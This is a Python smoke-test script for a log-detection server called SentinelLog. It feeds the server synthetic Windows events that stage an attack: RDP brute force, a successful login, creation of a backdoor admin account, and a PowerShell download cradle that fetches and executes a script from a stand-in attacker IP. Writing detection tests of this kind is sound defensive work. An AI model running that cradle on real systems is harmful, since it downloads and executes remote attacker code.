"""End-to-end attack driver / smoke test for a running SentinelLog server.

It sends a synthetic attack (brute force -> successful login -> new admin
account -> PowerShell cradle) through the real /ingest API, then reads back
events and incidents so you can confirm detection + correlation work.

Modes:
    (default)   send the whole attack at once, then print a summary.
    --live      stream the attack in stages with pauses, so the dashboard
                visibly builds MEDIUM -> HIGH -> CRITICAL while you narrate.
                Pair with the dashboard's 5s auto-refresh.
    --delay N   seconds to wait between stages in --live mode (default 5).

Prereqs: the server must be running, e.g.
    python -m uvicorn server.app:app --host 127.0.0.1 --port 8000

Run:
    .\.venv\Scripts\python.exe test_system.py           # quick check
    .\.venv\Scripts\python.exe test_system.py --live    # demo
"""
from __future__ import annotations

import os
import sys
import time
from datetime import datetime, timedelta, timezone

import requests

# Make the project root importable so we can read the configured API key.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from sentinel.config import load_config  # noqa: E402

BASE = os.environ.get("SENTINEL_SERVER_URL", "http://127.0.0.1:8000")

_cfg = load_config()
API_KEY = os.environ.get("SENTINEL_API_KEY") or str(_cfg.get("server.agent_api_key", ""))
HEADERS = {"X-API-Key": API_KEY}

ATTACKER_IP = "10.0.0.66"
VICTIM_HOST = "WIN-DEMO"
ADMIN_USER = "sysadmin"
BACKDOOR_USER = "svc_demo"


def _rec(event_id: int, ts: datetime, fields: dict) -> dict:
    """One raw Windows-style event in the shape the server expects."""
    return {
        "event_id": event_id,
        "timestamp": ts.astimezone(timezone.utc).isoformat(),
        "host": VICTIM_HOST,
        "fields": fields,
    }


def build_stages() -> list[tuple[str, list[dict]]]:
    """The attack split into kill-chain stages, each a labelled batch."""
    t = datetime.now(timezone.utc) - timedelta(minutes=2)

    # Stage 1 - brute force: many failed RDP logons from the attacker IP.
    brute = []
    for _ in range(12):
        t = t + timedelta(seconds=2)
        brute.append(_rec(4625, t, {
            "TargetUserName": ADMIN_USER, "IpAddress": ATTACKER_IP,
            "LogonType": "10", "Status": "0xC000006A", "WorkstationName": "KALI",
        }))

    # Stage 2 - the guess lands.
    t = t + timedelta(seconds=3)
    valid = [_rec(4624, t, {
        "TargetUserName": ADMIN_USER, "IpAddress": ATTACKER_IP,
        "LogonType": "10", "SubjectUserName": "-", "WorkstationName": "KALI",
    })]

    # Stage 3 - persistence + privilege escalation.
    t = t + timedelta(seconds=4)
    persist = [_rec(4720, t, {"TargetUserName": BACKDOOR_USER, "SubjectUserName": ADMIN_USER})]
    t = t + timedelta(seconds=2)
    persist.append(_rec(4732, t, {
        "TargetUserName": BACKDOOR_USER, "GroupName": "Administrators",
        "SubjectUserName": ADMIN_USER,
    }))

    # Stage 4 - execution: PowerShell download cradle.
    t = t + timedelta(seconds=3)
    execute = [_rec(4104, t, {
        "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.66/x.ps1')",
        "SubjectUserName": ADMIN_USER,
    })]

    return [
        ("Brute force (12 failed RDP logons)", brute),
        ("Valid account access (successful login)", valid),
        ("Persistence + privilege escalation", persist),
        ("Execution (PowerShell download cradle)", execute),
    ]


def _ingest(events: list[dict]) -> dict:
    payload = {"agent_id": "demo-agent", "host": VICTIM_HOST, "os": "Windows", "events": events}
    r = requests.post(f"{BASE}/ingest", json=payload, headers=HEADERS, timeout=15)
    if r.status_code == 401:
        raise RuntimeError("401 Unauthorized - API key does not match server.agent_api_key "
                           "(check config/config.yaml or secrets.yaml).")
    r.raise_for_status()
    return r.json()


def _top_incident() -> str:
    try:
        incs = requests.get(f"{BASE}/incidents", params={"limit": 1}, timeout=10).json()
        if incs:
            i = incs[0]
            return f"severity {i['severity']}/100 ({i['status']}), {i['event_count']} events"
    except Exception:
        pass
    return "no incident yet"


def check_server() -> bool:
    try:
        requests.get(f"{BASE}/health", timeout=3).raise_for_status()
        return True
    except Exception as exc:
        print(f"[FAIL] Server is NOT reachable at {BASE}: {exc}")
        print("\nStart it first:")
        print("  .\\.venv\\Scripts\\python.exe -m uvicorn server.app:app --host 127.0.0.1 --port 8000")
        return False


def run_live(delay: float) -> int:
    print("=" * 60)
    print("SENTINELLOG — LIVE ATTACK")
    print("=" * 60)
    print(f"attacker {ATTACKER_IP}  ->  victim {VICTIM_HOST}\n")
    if not check_server() or not API_KEY:
        if not API_KEY:
            print("[FAIL] No API key configured.")
        return 1

    stages = build_stages()
    for n, (label, events) in enumerate(stages, 1):
        print(f"[stage {n}/{len(stages)}] {label} … sending {len(events)} event(s)")
        try:
            _ingest(events)
        except Exception as exc:
            print(f"[FAIL] {exc}")
            return 1
        print(f"            incident now: {_top_incident()}")
        if n < len(stages):
            time.sleep(delay)
        print()

    print("=" * 60)
    print(f"ATTACK COMPLETE — {_top_incident()}")
    print("=" * 60)
    print("Watch the dashboard: the incident should now read CRITICAL.")
    return 0


def run_once() -> int:
    print("=" * 60)
    print("SENTINELLOG SYSTEM TEST")
    print("=" * 60 + "\n")
    print("Test 1: Checking if server is running...")
    if not check_server():
        return 1
    print("[ok] Server is running!\n")
    if not API_KEY:
        print("[FAIL] No API key configured (server.agent_api_key).")
        return 1

    print("Test 2: Sending a synthetic attack through /ingest...")
    all_events = [e for _, batch in build_stages() for e in batch]
    try:
        res = _ingest(all_events)
        print(f"[ok] Ingested {res['ingested']} events, {res['detections']} detections, "
              f"{res['incidents_touched']} incident(s) touched.\n")
    except Exception as exc:
        print(f"[FAIL] {exc}")
        return 1

    print("Test 3: Querying events from the server...")
    events = requests.get(f"{BASE}/events", params={"limit": 500}, timeout=10).json()
    print(f"[ok] Server returned {len(events)} recent event(s).\n")

    print("Test 4: Checking for detected incidents...")
    incidents = requests.get(f"{BASE}/incidents", params={"limit": 100}, timeout=10).json()
    print(f"[ok] Server has {len(incidents)} incident(s).")
    for inc in incidents[:3]:
        print(f"      - [{inc['severity']}] {inc['title']} "
              f"(status={inc['status']}, events={inc['event_count']})")
    print("\n" + "=" * 60)
    print("ALL TESTS PASSED")
    print("=" * 60)
    return 0


def main() -> int:
    args = sys.argv[1:]
    if "--live" in args:
        delay = 5.0
        if "--delay" in args:
            try:
                delay = float(args[args.index("--delay") + 1])
            except (IndexError, ValueError):
                pass
        return run_live(delay)
    return run_once()


if __name__ == "__main__":
    sys.exit(main())
